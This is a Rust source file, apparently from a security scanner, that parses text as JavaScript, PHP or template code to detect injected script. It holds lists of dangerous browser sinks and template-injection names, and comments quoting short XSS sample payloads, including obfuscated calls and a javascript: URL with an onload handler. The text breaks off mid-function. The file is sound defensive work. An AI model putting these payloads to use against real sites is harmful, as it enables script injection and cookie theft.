//! Reads a text as code of the languages that look like C: JavaScript, PHP, and what templates have in their brackets.
//!
//! All of them have values with operators between them, and brackets that close. That is enough to tell code from signs that only look like
//! it, and to see what the code would call.
use super::{
    effort,
    words::{Signs, Words, places},
};
use memchr::{memchr, memmem};

#[derive(Clone, Copy, PartialEq, Debug)]
pub enum Kind {
    /// In the browser.
    Page,
    Php,
    Template,
}

/// What a piece of code does.
#[derive(Default, Clone, Copy, Debug)]
struct Acts {
    /// It calls something.
    calls: bool,
    /// One of the names that a language has for reaching the system or the page.
    reaches: bool,
    /// It works something out: 7*7, a['b'], a|b
    computes: bool,
    /// It gives a new value to a part of the page: document.x=1, location=x
    sets: bool,
    /// It has a command between backquotes, which PHP gives to a shell.
    commands: bool,
    /// Brackets are open at its end.
    is_open: bool,
    /// It puts the name of something together from many pieces.
    hides_name: bool,
}

impl Acts {
    fn reach(self) -> bool {
        self.reaches && (self.calls || self.sets)
    }
}

#[derive(Clone, Copy, PartialEq)]
enum Open {
    /// A list or a group.
    Plain,
    /// a[…]
    Index,
    /// The brackets behind if, for and while: a statement follows.
    Head,
    /// The brackets of a function that is written here: its body follows.
    Parameters,
    Block,
    Object,
}

/// Words with a value behind them.
static BEFORE: Words = Words::new(&[
    "new",
    "typeof",
    "void",
    "delete",
    "await",
    "yield",
    "return",
    "throw",
    "else",
    "do",
    "case",
    "echo",
    "print",
    "not",
    "var",
    "let",
    "const",
    "try",
    "finally",
    "global",
    "include",
    "include_once",
    "require_once",
    "extends",
    "clone",
    "async",
    "static",
]);
/// The same, but JavaScript has them as names.
static NOT_IN_PAGE: Words = Words::new(&["echo", "print", "not", "global", "include", "include_once", "require_once", "clone"]);
/// Words at the start of a statement of a template.
static STATEMENTS: Words = Words::new(&[
    "for", "if", "elif", "elsif", "unless", "while", "set", "with", "from", "include", "import", "extends", "macro", "call", "filter",
    "block", "assign", "capture", "debug",
]);
/// Words between two values.
static BETWEEN: Words = Words::new(&["in", "of", "instanceof", "and", "or", "xor", "is", "as", "if", "else", "matches", "div", "extends"]);
static HEADS: Words = Words::new(&["if", "for", "while", "with", "switch", "catch", "foreach"]);

static OPERATORS: Signs = Signs::new(&[
    b">>>=", b"===", b"!==", b"**=", b"<<=", b">>=", b">>>", b"&&=", b"||=", b"??=", b"<=>", b"=>", b"==", b"!=", b"<>", b"<=", b">=",
    b"&&", b"||", b"??", b"?:", b"**", b"<<", b">>", b"+=", b"-=", b"*=", b"/=", b"%=", b"&=", b"|=", b"^=", b".=", b"~=", b"=~", b"!~",
    b"..", b"=", b"<", b">", b"+", b"-", b"*", b"/", b"%", b"&", b"|", b"^", b"?", b":", b",", b"~", b".",
]);

/// What reaches out of the code: the page and its visitor. These words are used for nothing else.
static IN_PAGE: Words = Words::new(&[
    "alert",
    "confirm",
    "prompt",
    "eval",
    "settimeout",
    "setinterval",
    "fetch",
    "xmlhttprequest",
    "importscripts",
    "globalthis",
    "innerhtml",
    "outerhtml",
    "atob",
    "execscript",
    "reflect",
    "onerror",
    "constructor",
    "__definegetter__",
    "__definesetter__",
    "__lookupgetter__",
    "__proto__",
]);
/// Names that other programs have as well, so they count only where something is done with them: location=x, top['a'], document.x
static HOLDERS: Words = Words::new(&[
    "document",
    "window",
    "location",
    "self",
    "top",
    "parent",
    "frames",
    "opener",
    "navigator",
    "navigation",
    "localstorage",
    "sessionstorage",
    "string",
]);
/// What a page has that is worth something to somebody else. The functions of its own scripts say nothing: document.hideMenu()
static OF_DOCUMENT: Words = Words::new(&[
    "activeelement",
    "addeventlistener",
    "adoptnode",
    "all",
    "anchors",
    "append",
    "appendchild",
    "applets",
    "baseuri",
    "body",
    "childnodes",
    "children",
    "close",
    "constructor",
    "cookie",
    "currentscript",
    "defaultview",
    "designmode",
    "dispatchevent",
    "documentelement",
    "documenturi",
    "domain",
    "embeds",
    "evaluate",
    "execcommand",
    "firstchild",
    "forms",
    "head",
    "images",
    "implementation",
    "importnode",
    "insertbefore",
    "lastchild",
    "links",
    "location",
    "open",
    "parentwindow",
    "plugins",
    "prepend",
    "referrer",
    "replacechildren",
    "scripts",
    "stylesheets",
    "textcontent",
    "title",
    "url",
    "write",
    "writeln",
]);
/// The same for what can be called: open(x)
static CALLABLE: Words = Words::new(&["open", "print", "write", "writeln", "import", "string"]);

static IN_TEMPLATE: Words = Words::new(&[
    "config",
    "self",
    "request",
    "constructor",
    "process",
    "global",
    "settings",
    "env",
    "_self",
    "application",
    "session",
    "class",
    "runtime",
    "getruntime",
    "exec",
    "system",
    "popen",
    "subclasses",
    "globals",
    "builtins",
    "init",
    "mro",
    "base",
    "bases",
    "import",
    "lipsum",
    "cycler",
    "joiner",
    "namespace",
    "url_for",
    "get_flashed_messages",
    "dump",
    "app",
    "param",
    "header",
    "cookie",
    "pagecontext",
    "requestscope",
    "sessionscope",
    "applicationscope",
    "jndi",
    "java",
    "javax",
    "sys",
    "ctx",
    "lower",
    "upper",
    "date",
    "main",
    "script",
    "spring",
    "web",
    "file",
    "kernel",
    "io",
    "ir",
    "dir",
    "phpversion",
    "include",
    "php",
]);

struct Reader<'a> {
    s: &'a [u8],
    at: usize,
    kind: Kind,
    acts: Acts,
}

fn is_name(c: u8) -> bool {
    c.is_ascii_alphanumeric() || matches!(c, b'_' | b'$') || c >= 0x80
}

fn among(word: &[u8], names: &[&str]) -> bool {
    names.iter().any(|name| word.eq_ignore_ascii_case(name.as_bytes()))
}

/// Whether `s` holds code that does something, also behind the end of a text in quotes, of a comment and of a line.
pub fn runs(s: &[u8], kind: Kind) -> bool {
    let does = |from: usize, is_value: bool| {
        let renames = |acts: Acts| kind == Kind::Page && acts.calls && acts.computes && names_page(&s[from..]);
        read(&s[from..], kind, is_value, None).is_some_and(|(acts, _)| acts.reach() || renames(acts))
    };
    does(0, false)
        || does(0, true)
        || b"'\"`".iter().copied().any(|quote| memchr(quote, s).is_some_and(|at| does(at + 1, true)))
        || memmem::find(s, b"*/").is_some_and(|at| does(at + 2, false))
        || memchr(b'\n', s).is_some_and(|at| does(at + 1, false))
        || places(s, b"${").any(|at| read(&s[at + 2..], kind, false, Some(b"}")).is_some_and(|(acts, _)| acts.reach()))
}

/// Whether a short text is nothing but a script that asks the visitor something or runs a text: `[1].forEach(alert)`. People write `alert (1)` and
/// `prompt(s)` too.
pub fn is_script(s: &[u8]) -> bool {
    const NAMES: [&str; 4] = ["alert", "confirm", "prompt", "eval"];
    let s = s.trim_ascii();
    let is_word = || {
        let (name, rest) = s.split_at(s.iter().take_while(|c| is_name(**c)).count());
        let inside = rest.trim_ascii_start().strip_prefix(b"(").and_then(|rest| rest.strip_suffix(b")"));
        among(name, &NAMES)
            && inside.is_some_and(|inside| {
                let is_plain = inside.iter().all(|c| c.is_ascii_alphanumeric() || b" ,.!?-/".contains(c));
                inside.eq_ignore_ascii_case(b"s") || is_plain && matches!(rest.first(), Some(b' ' | b'\t'))
            })
    };
    s.len() <= 256
        && NAMES.iter().any(|name| memmem::find(s, name.as_bytes()).is_some())
        && !is_word()
        && read(s, Kind::Page, false, None).is_some_and(|(acts, _)| acts.reach())
}

/// Whether the text calls something whose name it puts together from many pieces: `[][(![]+[])[+[]]+(![]+[])[!+[]+!+[]]+…]()`. Nobody writes so for
/// people to read.
pub fn is_riddle(s: &[u8]) -> bool {
    memchr::memchr_iter(b'+', s).nth(5).is_some()
        && memchr(b'[', s).is_some()
        && memchr(b'(', s).is_some()
        && [false, true]
            .into_iter()
            .any(|is_value| read(s, Kind::Page, is_value, None).is_some_and(|(acts, _)| acts.hides_name && acts.calls))
}

/// Whether words end a text in quotes and code with comments in it goes on: `some words';/*a*/location/*b*/=name//`. A script that somebody shows
/// to others has signs of code in front of its first quote too.
pub fn goes_on(s: &[u8]) -> bool {
    memmem::find(s, b"/*").is_some()
        && memchr::memchr2(b'\'', b'"', s).is_some_and(|at| {
            let is_told = s[..at].iter().all(|c| c.is_ascii_alphanumeric() || *c >= 0x80 || b" .,!?:-".contains(c));
            is_told && read(&s[at + 1..], Kind::Page, true, None).is_some_and(|(acts, _)| acts.reach())
        })
}

/// What stands behind `javascript:`. Whatever cannot be read, and could call something, counts too.
pub fn runs_in_address(s: &[u8]) -> bool {
    match read(s, Kind::Page, false, None) {
        Some((acts, _)) => acts.reach() || acts.calls && (begins_with_comment(s) || holds_tag(s)),
        None => s.iter().any(|c| matches!(c, b'(' | b'`' | b'=')) && !is_idle(s),
    }
}

/// Whether a text in quotes begins a tag. A browser shows what such an address gives back as a page: `javascript:decodeURI("<svg onload="+a+">")`
fn holds_tag(s: &[u8]) -> bool {
    let Some(quote) = memchr::memchr3(b'"', b'\'', b'`', s) else { return false };
    let behind = &s[quote..];
    memchr::memchr_iter(b'<', behind).any(|at| behind.get(at + 1).is_some_and(u8::is_ascii_alphabetic))
}

/// What stands in an attribute such as onload. The functions of the page itself say nothing: onclick="showMenu(this)". `is_foreign`: the attribute
/// does not belong to a tag of its own text, so there they say enough.
pub fn runs_in_event(s: &[u8], is_foreign: bool) -> bool {
    match read(s, Kind::Page, false, None) {
        Some((acts, _)) => acts.reach() || acts.calls && (is_foreign || begins_with_comment(s) || names_page(s)),
        None => s.iter().any(|c| matches!(c, b'(' | b'`' | b'=')) && !is_idle(s),
    }
}

/// Nobody explains the code of an attribute within it. Who hides something there does: onclick="/*a lamp*/x()"
fn begins_with_comment(s: &[u8]) -> bool {
    let s = s.trim_ascii_start();
    s.starts_with(b"/*") || s.starts_with(b"//")
}

/// Whether this only leads to another page, as a link does: location.href='https://example.com/a'
pub(super) fn opens_page(s: &[u8]) -> bool {
    let s = s.trim_ascii();
    let s = s.strip_suffix(b";").unwrap_or(s);
    let Some((name, value)) = s.iter().position(|c| matches!(c, b'=' | b'(')).map(|at| (s[..at].trim_ascii(), s[at + 1..].trim_ascii()))
    else {
        return false;
    };
    let value = value.strip_suffix(b")").filter(|_| name.ends_with(b"replace") || name.ends_with(b"assign")).unwrap_or(value);
    let [quote @ (b'\'' | b'"'), address @ .., last] = value else { return false };
    let is_address = address.starts_with(b"/") || address.starts_with(b"https://") || address.starts_with(b"http://");
    let parts: Vec<_> = name.split(|c| *c == b'.').collect();
    quote == last
        && is_address
        && !address.iter().any(|c| c == quote || matches!(c, b'\\' | b'<'))
        && parts
            .iter()
            .all(|part| among(part, &["window", "document", "self", "this", "top", "parent", "location", "href", "replace", "assign"]))
}

/// Whether the text is one function from its beginning to its end that nobody calls: `function(a){b(a)}` or `()=>{b()}`. Put into a script as it is, it
/// does nothing. Templates and patterns can hide where a function ends, so with one of them nothing is certain.
pub(super) fn is_uncalled(s: &[u8]) -> bool {
    let s = s.trim_ascii();
    let rest = s.strip_prefix(b"async").map_or(s, <[u8]>::trim_ascii_start);
    let (rest, is_arrow) = match rest.strip_prefix(b"function") {
        Some(rest) => (rest.trim_ascii_start(), false),
        None => (rest, true),
    };
    let rest = &rest[rest.iter().take_while(|c| is_name(**c)).count()..];
    let inside = |c: &u8| is_name(*c) || matches!(c, b',' | b'.') || c.is_ascii_whitespace();
    let rest = match rest.strip_prefix(b"(") {
        Some(names) => names[names.iter().take_while(|c| inside(c)).count()..].strip_prefix(b")"),
        None => is_arrow.then_some(rest),
    };
    let Some(rest) = rest.map(<[u8]>::trim_ascii_start) else { return false };
    let Some(body) = (if is_arrow { rest.strip_prefix(b"=>").map(<[u8]>::trim_ascii_start) } else { Some(rest) }) else { return false };
    if effort::spend(body.len() / 4) {
        return false;
    }
    let (mut at, mut depth) = (0, 0usize);
    while let Some(c) = body.get(at) {
        match c {
            b'{' => depth += 1,
            b'}' if depth == 1 => return at + 1 == body.len(),
            b'}' => depth -= 1,
            b'"' | b'\'' => loop {
                at += 1;
                match body.get(at) {
                    Some(b'\\') => at += 1,
                    Some(b'\r' | b'\n') | None => return false,
                    Some(end) if end == c => break,
                    _ => {}
                }
            },
            b'/' if depth > 0 && body.get(at + 1) == Some(&b'*') => match memmem::find(&body[at + 2..], b"*/") {
                Some(length) => at += length + 3,
                None => return false,
            },
            b'/' if depth > 0 && body.get(at + 1) == Some(&b'/') => {
                let end = memchr::memchr2(b'\r', b'\n', &body[at..]);
                let line = &body[at..end.map_or(body.len(), |end| at + end)];
                // Two more signs end a line in a script.
                let other = memmem::find_iter(line, b"\xe2\x80").find(|end| matches!(line.get(end + 2), Some(0xa8 | 0xa9)));
                match other.or(end) {
                    Some(length) => at += length,
                    None => return false,
                }
            }
            b'/' | b'`' | b'\\' => return false,
            // <!-- and --> begin comments as well.
            b'-' | b'!' if matches!(body.get(at + 1..at + 3), Some(b"->" | b"--")) => return false,
            _ if depth == 0 => return false,
            _ => {}
        }
        at += 1;
    }
    false
}

/// Whether the page itself is a value here: a={x:document}, or y=top;y[x]()
fn names_page(s: &[u8]) -> bool {
    let calls_part = memmem::find(s, b"](").is_some();
    let is_renamed = |word: &str| {
        memmem::find_iter(s, word).any(|at| {
            let value = s[..at].trim_ascii_end().strip_suffix(b"=").and_then(|front| front.trim_ascii_end().last());
            value.is_some_and(|c| is_name(*c)) && matches!(after_blanks(&s[at + word.len()..]).first(), Some(b',' | b';' | b')'))
        })
    };
    if calls_part && ["top", "self", "window", "parent", "globalThis", "frames", "document"].into_iter().any(is_renamed) {
        return true;
    }
    [&b"document"[..], b"window"]
        .iter()
        .any(|word| memmem::find_iter(s, word).any(|at| after_blanks(&s[at + word.len()..]).first() == Some(&b'}')))
}

/// javascript:(void) and javascript:void(*) are mistakes that do nothing.
fn is_idle(s: &[u8]) -> bool {
    let is_idle = |word: &[u8]| word.is_empty() || among(word, &["void", "undefined", "null", "false", "true", "return", "0"]);
    s.iter().all(|c| is_name(*c) || b"()*;,. \t\r\n".contains(c)) && s.split(|c| !is_name(*c)).all(is_idle)
}

/// Reads code to `end`, or to the end of the text. `is_value`: a value stands before it. Returns what it does and where it ends.
/// Nothing: this is no code.
fn read(s: &[u8], kind: Kind, is_value: bool, end: Option<&[u8]>) -> Option<(Acts, usize)> {
    if effort::is_over() {
        return None;
    }
    let mut r = Reader { s, at: 0, kind, acts: Acts::default() };
    let read = r.code(is_value, end);
    // PHP and templates have more to look up for each word.
    effort::spend(4 + r.at * [2, 4, 8][kind as usize]);
    read.map(|()| (r.acts, r.at))
}

impl Reader<'_> {
    fn follows(&self, text: &[u8]) -> bool {
        self.s[self.at..].starts_with(text)
    }

    /// Goes over blanks and comments. Returns whether there was a new line.
    fn skip(&mut self) -> bool {
        let mut line = false;
        while let Some(c) = self.s.get(self.at) {
            match c {
                b'\n' | b'\r' => {
                    line = true;
                    self.at += 1;
                }
                0..=b' ' => self.at += 1,
                b'/' if self.follows(b"//") => self.skip_line(),
                b'#' if self.kind == Kind::Php => self.skip_line(),
                b'/' if self.follows(b"/*") => {
                    self.at = memmem::find(&self.s[self.at + 2..], b"*/").map_or(self.s.len(), |n| self.at + n + 4)
                }
                b'<' if self.follows(b"<!--") => self.skip_line(),
                // At the start of a line this begins a comment too.
                b'-' if self.follows(b"-->") && (line || self.at == 0) && self.kind == Kind::Page => self.skip_line(),
                _ => break,
            }
        }
        line
    }

    /// Whether the `.` or `?.` here has a comment or the end of a line behind it, or blanks on both sides.
    fn divides(&self) -> bool {
        let rest = &self.s[self.at..];
        let rest = rest.strip_prefix(b"?").unwrap_or(rest);
        let is_behind_blank = self.at > 0 && self.s[self.at - 1].is_ascii_whitespace();
        matches!(rest, [b'.', b'/', b'*', ..] | [b'.', b'\r' | b'\n', ..]) || is_behind_blank && matches!(rest, [b'.', b' ' | b'\t', ..])
    }

    fn skip_line(&mut self) {
        self.at = memchr::memchr2(b'\n', b'\r', &self.s[self.at..]).map_or(self.s.len(), |n| self.at + n);
    }

    /// A text in quotes. One that goes on behind the end is closed by the program, if it is short.
    fn quoted(&mut self, quote: u8) -> Option<()> {
        let start = self.at + 1;
        // ''a'' is what a database makes of 'a'.
        if self.s.get(start) == Some(&quote) && self.s.get(start + 1).is_some_and(|c| is_name(*c)) {
            self.at = start + 1 + memmem::find(&self.s[start + 1..], &[quote, quote])? + 2;
            return Some(());
        }
        if quote == b'`' && self.kind == Kind::Php {
            let end = memchr(b'`', &self.s[start..]).map_or(self.s.len(), |n| start + n);
            self.acts.commands |= super::shell::is_command_line(&self.s[start..end]);
        }
        let mut at = start;
        while let Some(c) = self.s.get(at) {
            match c {
                b'\\' => at += 1,
                // `${`a`}lert`: a text within a text
                b'$' if quote == b'`' && self.kind == Kind::Page && self.s.get(at + 1) == Some(&b'{') => {
                    at = end_of_part(self.s, at + 2).unwrap_or(at);
                }
                b'\n' if quote != b'`' && self.kind != Kind::Php => {
                    self.at = at;
                    return None;
                }
                c if *c == quote => {
                    self.at = at + 1;
                    if quote == b'`' && self.kind == Kind::Page {
                        self.parts(&self.s[start..at]);
                    }
                    return Some(());
                }
                _ => {}
            }
            at += 1;
        }
        self.at = self.s.len();
        // The program closes it. Behind code that has done something already it may be as long as it likes.
        (self.s.len() - start < 32 || self.acts.reach()).then_some(())
    }

    /// What stands within a text between backquotes, where there can be no other one: `${alert}`
    fn parts(&mut self, text: &[u8]) {
        for at in places(text, b"${") {
            if let Some((acts, _)) = read(&text[at + 2..], Kind::Page, false, Some(b"}")) {
                self.acts.reaches |= acts.reaches;
                self.acts.calls |= acts.calls;
            }
        }
    }

    fn code(&mut self, mut is_value: bool, end: Option<&[u8]>) -> Option<()> {
        let mut open: Vec<Open> = Vec::new();
        // Where the indexes that are open begin.
        let mut index = Vec::new();
        // What is in front of the next bracket.
        let mut callee: Option<(usize, usize)> = None;
        // Where the last number or text in quotes ended.
        let mut literal = usize::MAX;
        // Whether that is a part of something else: a.b
        let mut is_part = false;
        let mut head = false;
        let mut parameters = false;
        // A value may be missing: at the start, behind an opening bracket, a semicolon or a comma.
        let mut may_miss = true;
        // Whether a statement has ended. What begins behind it, the program may end: 1;alert(1);var a=
        let mut has_ended = false;
        loop {
            let line = self.skip();
            if open.is_empty()
                && let Some(end) = end
                && self.follows(end)
            {
                self.at += end.len();
                return (is_value || may_miss).then_some(());
            }
            let Some(&c) = self.s.get(self.at) else {
                // Brackets that are open here are closed by the program.
                self.acts.is_open = !open.is_empty();
                // What a value is missing for, as in '+alert(1)+', the program has too.
                let goes_on = self.kind == Kind::Page && self.acts.reach();
                return (end.is_none() && (is_value || may_miss || goes_on || has_ended && open.is_empty()) && open.len() < 4)
                    .then_some(());
            };
            if is_value {
                match c {
                    // This [answer](https://a.example/b) is a link in Markdown. No argument begins with a name and a colon.
                    b'(' if self.follows(b"(http://") || self.follows(b"(https://") => return None,
                    b'(' => {
                        let name = callee.take().map_or(&b""[..], |(from, to)| &self.s[from..to]);
                        head = !is_part && HEADS.has(name);
                        parameters |= name.eq_ignore_ascii_case(b"function");
                        if !head && !parameters {
                            self.acts.calls = true;
                        }
                        open.push(if head {
                            Open::Head
                        } else if parameters {
                            Open::Parameters
                        } else {
                            Open::Plain
                        });
                        parameters = false;
                        (is_value, may_miss) = (false, true);
                        self.at += 1;
                    }
                    b'[' => {
                        callee = None;
                        self.acts.computes = true;
                        index.push(self.at + 1);
                        open.push(Open::Index);
                        (is_value, may_miss) = (false, false);
                        self.at += 1;
                    }
                    b'{' if self.kind != Kind::Template => {
                        open.push(Open::Block);
                        (is_value, may_miss) = (false, true);
                        self.at += 1;
                    }
                    b')' | b']' | b'}' => {
                        let last = open.pop();
                        let fits = match (last, c) {
                            (Some(Open::Plain | Open::Head | Open::Parameters), b')')
                            | (Some(Open::Plain | Open::Index), b']')
                            | (Some(Open::Block | Open::Object), b'}') => true,
                            // The text closes what the program has opened.
                            (None, _) => end.is_none(),
                            _ => false,
                        };
                        if !fits {
                            return None;
                        }
                        self.at += 1;
                        callee = None;
                        if last == Some(Open::Index)
                            && let Some(from) = index.pop()
                        {
                            // a['b']=c gives a new value to a part too. Nobody works out the name of a part from pieces but to hide it: a['al'+'ert']
                            let inside = &self.s[from..self.at - 1];
                            let is_made = || {
                                !effort::spend(inside.len() / 8)
                                    && inside.contains(&b'+')
                                    && (inside.iter().any(|c| matches!(c, b'\'' | b'"' | b'`'))
                                        || after_blanks(&self.s[self.at..]).starts_with(b"(")
                                        || memchr::memchr_iter(b'+', inside).nth(5).is_some())
                            };
                            if self.kind != Kind::Php && is_made() {
                                self.acts.reaches = true;
                                self.acts.hides_name |= memchr::memchr_iter(b'+', inside).nth(5).is_some();
                            }
                            // []['constructor'] is [].constructor
                            self.acts.reaches |= self.kind == Kind::Page
                                && matches!(inside.trim_ascii(), [a @ (b'\'' | b'"' | b'`'), word @ .., b] if a == b && IN_PAGE.has(word));
                            (callee, is_part) = (Some((from, self.at - 1)), true);
                        }
                        // Behind if (…) and behind a block a new statement can begin.
                        (is_value, may_miss) = match last {
                            Some(Open::Head) => (false, true),
                            Some(Open::Block) | None if c == b'}' => (self.skip_to_operator(), true),
                            _ => (true, false),
                        };
                    }
                    b';' => {
                        self.at += 1;
                        callee = None;
                        has_ended |= open.is_empty();
                        (is_value, may_miss) = (false, true);
                    }
                    b'`' => {
                        // alert`1`
                        self.acts.calls = true;
                        self.quoted(b'`')?;
                    }
                    b'\'' | b'"' => {
                        // The program closes a text that ends here.
                        self.at += 1;
                        self.skip();
                        if self.at < self.s.len() {
                            return None;
                        }
                    }
                    // a./*b*/c is a.c, and a . c too. People write a blank only behind a full stop.
                    b'.' | b'?' if self.kind == Kind::Page && self.divides() => {
                        let rest = after_blanks(&self.s[self.at + if c == b'.' { 1 } else { 2 }..]);
                        self.at = self.s.len() - rest.len();
                        if c == b'?' && matches!(rest.first(), Some(b'(' | b'[' | b'`')) {
                            continue;
                        }
                        if !rest.first().is_some_and(|c| is_name(*c) && !c.is_ascii_digit()) {
                            return None;
                        }
                        callee = Some(self.name(true));
                        is_part = true;
                    }
                    _ if self.follows(b"?.")
                        || self.follows(b"->")
                        || self.follows(b"::")
                        || c == b'.' && self.s.get(self.at + 1).is_some_and(|c| is_name(*c) && !c.is_ascii_digit()) =>
                    {
                        self.at += if c == b'.' { 1 } else { 2 };
                        if self.s.get(self.at).is_some_and(|c| is_name(*c)) {
                            callee = Some(self.name(true));
                            is_part = true;
                        } else if !matches!(self.s.get(self.at), Some(b'(' | b'[' | b'{')) {
                            return None;
                        }
                    }
                    c if is_name(c) => {
                        let (from, to) = self.name(false);
                        let word = &self.s[from..to];
                        if BETWEEN.has(word) {
                            (is_value, may_miss) = (false, false);
                        } else if line || self.kind == Kind::Php && head {
                            // A new line begins a new statement.
                            self.at = from;
                            (is_value, may_miss) = (false, true);
                        } else if self.s[..from].trim_ascii_end().ends_with(b"function")
                            || callee.is_some_and(|(a, b)| self.s[a..b].eq_ignore_ascii_case(b"function"))
                        {
                            // function name()
                            parameters = true;
                            callee = None;
                        } else if callee.is_some_and(|(a, b)| self.s[a..b].eq_ignore_ascii_case(b"class")) {
                            callee = None;
                        } else if !open.is_empty() && callee.is_some_and(|(a, b)| !is_part && among(&self.s[a..b], &["get", "set"])) {
                            // {get name(){…}}
                            callee = Some((from, to));
                        } else {
                            return None;
                        }
                    }
                    b'+' | b'-' if self.follows(b"++") || self.follows(b"--") => self.at += 2,
                    _ => {
                        let sign = OPERATORS.at(&self.s[self.at..])?;
                        // 1=a: a number takes no new value, so a browser runs nothing of all this.
                        if sign == b"="
                            && self.kind == Kind::Page
                            && self.s.get(literal..self.at).is_some_and(|between| between.trim_ascii().is_empty())
                        {
                            return None;
                        }
                        self.at += sign.len();
                        if sign == b"="
                            && let Some((from, to)) = callee.take()
                        {
                            let name = &self.s[from..to];
                            self.acts.sets |= is_part
                                || among(name, &["location", "formaction", "srcdoc"])
                                || self.kind == Kind::Page && super::page::is_event(name);
                        }
                        callee = None;
                        self.acts.computes |= !matches!(sign, b"," | b"." | b":" | b"=");
                        (is_value, may_miss) = (false, matches!(sign, b"," | b"=>" | b":"));
                    }
                }
                continue;
            }
            match c {
                b'\'' | b'"' | b'`' => {
                    self.quoted(c)?;
                    is_value = true;
                    literal = self.at;
                }
                b'(' | b'[' | b'{' => {
                    open.push(match c {
                        b'{' if may_miss => Open::Block,
                        b'{' => Open::Object,
                        _ => Open::Plain,
                    });
                    may_miss = true;
                    self.at += 1;
                }
                b')' | b']' | b'}' if may_miss => {
                    let last = open.pop();
                    let fits = match (last, c) {
                        (Some(Open::Plain | Open::Head | Open::Parameters), b')')
                        | (Some(Open::Plain | Open::Index), b']')
                        | (Some(Open::Block | Open::Object), b'}') => true,
                        (None, _) => end.is_none(),
                        _ => false,
                    };
                    if !fits {
                        return None;
                    }
                    self.at += 1;
                    if last == Some(Open::Index) {
                        index.pop();
                    }
                    (is_value, may_miss) = if last == Some(Open::Block) { (self.skip_to_operator(), true) } else { (true, false) };
                    callee = None;
                }
                b';' if may_miss => self.at += 1,
                b',' if may_miss && !open.is_empty() => self.at += 1,
                b'0'..=b'9' => {
                    let length = self.s[self.at..]
                        .iter()
                        .position(|c| !c.is_ascii_alphanumeric() && *c != b'.' && *c != b'_')
                        .unwrap_or(self.s.len() - self.at);
                    self.at += length;
                    is_value = true;
                    literal = self.at;
                }
                b'.' if self.follows(b"...") => self.at += 3,
                b'.' if self.s.get(self.at + 1).is_some_and(u8::is_ascii_digit) => {
                    self.at += 1;
                }
                // A regular expression
                b'/' if self.kind != Kind::Php => {
                    let rest = &self.s[self.at + 1..];
                    let length = rest.iter().position(|c| matches!(c, b'/' | b'\n')).filter(|n| *n > 0 && rest[*n] == b'/')?;
                    self.at += length + 2;
                    while self.s.get(self.at).is_some_and(u8::is_ascii_lowercase) {
                        self.at += 1;
                    }
                    is_value = true;
                }
                b'!' | b'~' | b'+' | b'-' | b'@' | b'&' => self.at += 1,
                // {*name(){…}}
                b'*' if may_miss && matches!(open.last(), Some(Open::Block | Open::Object)) && self.kind == Kind::Page => self.at += 1,
                c if is_name(c) || c == b'\\' && self.kind != Kind::Template => {
                    if c == b'\\' && self.s.get(self.at + 1) != Some(&b'u') && self.kind != Kind::Php {
                        return None;
                    }
                    let (from, to) = self.name(false);
                    let word = &self.s[from..to];
                    if BEFORE.has(word) && !(self.kind == Kind::Page && NOT_IN_PAGE.has(word))
                        || self.kind == Kind::Template && STATEMENTS.has(word) && self.s[..from].trim_ascii().is_empty()
                    {
                        may_miss = among(word, &["else", "do", "return", "try", "finally", "yield", "async"]);
                        self.acts.calls |= among(word, &["print", "echo", "include", "include_once", "require_once"])
                            && self.s[self.at..].trim_ascii_start().starts_with(b"(");
                        continue;
                    }
                    callee = Some((from, to));
                    is_part = false;
                    is_value = true;
                }
                _ => return None,
            }
            if is_value {
                may_miss = false;
            }
        }
    }

    /// Behind a block: whether an operator goes on with it, as in {}.a or {}(). Otherwise a new statement begins.
    fn skip_to_operator(&mut self) -> bool {
        self.skip();
        matches!(
            self.s.get(self.at),
            Some(b'.' | b'(' | b')' | b',' | b';' | b'?' | b':' | b'=' | b'\'' | b'"' | b'|' | b'}' | b']' | b'*' | b'%' | b'^')
        )
    }

    /// Reads a name and notes what it stands for. `is_part`: it belongs to what is before it, as b in a.b
    fn name(&mut self, is_part: bool) -> (usize, usize) {
        let from = self.at;
        while let Some(c) = self.s.get(self.at) {
            match c {
                // \u0061lert
                b'\\' if self.s.get(self.at + 1) == Some(&b'u') => {
                    self.acts.reaches = true;
                    self.at += 2;
                }
                b'\\' if self.kind == Kind::Php => self.at += 1,
                b'{' | b'}' if self.s[from..self.at].ends_with(b"\\u") => self.at += 1,
                c if is_name(*c) => self.at += 1,
                _ => break,
            }
        }
        if self.at == from {
            self.at += 1;
        }
        let word = &self.s[from..self.at];
        self.acts.reaches |= self.kind != Kind::Page && word.starts_with(b"__") && word.ends_with(b"__") && word.len() > 4
            || match self.kind {
                Kind::Page => IN_PAGE.has(word) || word == b"Function" || self.is_used(word, is_part),
                Kind::Template => IN_TEMPLATE.has(word),
                Kind::Php => false,
            };
        (from, self.at)
    }

    /// Whether something is done with a name that other programs have as well.
    fn is_used(&self, word: &[u8], is_part: bool) -> bool {
        let rest = after_blanks(&self.s[self.at..]);
        let is_set = rest.starts_with(b"=") && !rest.starts_with(b"==") && !rest.starts_with(b"=>");
        if is_part {
            // new Image().src='//example.com', forms[0].action='//example.com': something goes to another server or comes from there.
            let is_elsewhere = || {
                let value = after_blanks(&rest[1..]);
                matches!(value.first(), Some(b'\'' | b'"' | b'`'))
                    && [&b"//"[..], b"http://", b"https://"].iter().any(|front| value[1..].starts_with(front))
            };
            return is_set
                && (among(word, &["location", "cookie"])
                    || self.kind == Kind::Page && among(word, &["src", "action", "formaction"]) && is_elsewhere());
        }
        // (window)['alert']
        let rest = if word.eq_ignore_ascii_case(b"window") || word.eq_ignore_ascii_case(b"self") {
            after_blanks(&rest[rest.iter().take_while(|c| **c == b')').count()..])
        } else {
            rest
        };
        match rest {
            [b'(' | b'`', ..] => CALLABLE.has(word),
            [b'[', ..] => HOLDERS.has(word) || among(word, &["this", "name", "attributes"]),
            [b'.', of @ ..] | [b'?', b'.', of @ ..] => HOLDERS.has(word) && (!word.eq_ignore_ascii_case(b"document") || is_of_document(of)),
            _ => is_set && among(word, &["location", "name", "formaction", "srcdoc"]),
        }
    }
}

/// Where the part of a text between backquotes ends that begins at `from`, behind its `${`. Nobody puts more than a few into one another.
fn end_of_part(s: &[u8], from: usize) -> Option<usize> {
    let mut open = vec![b'{'];
    let mut at = from;
    while let Some(c) = s.get(at) {
        match (open.last()?, c) {
            (_, b'\\') => at += 1,
            (b'`', b'`') => _ = open.pop(),
            (b'`', b'$') if s.get(at + 1) == Some(&b'{') => {
                open.push(b'{');
                at += 1;
            }
            (b'{', b'`' | b'{') => open.push(*c),
            (b'{', b'}') => {
                open.pop();
                if open.is_empty() {
                    return Some(at);
                }
            }
            _ => {}
        }
        if open.len() > 8 {
            return None;
        }
        at += 1;
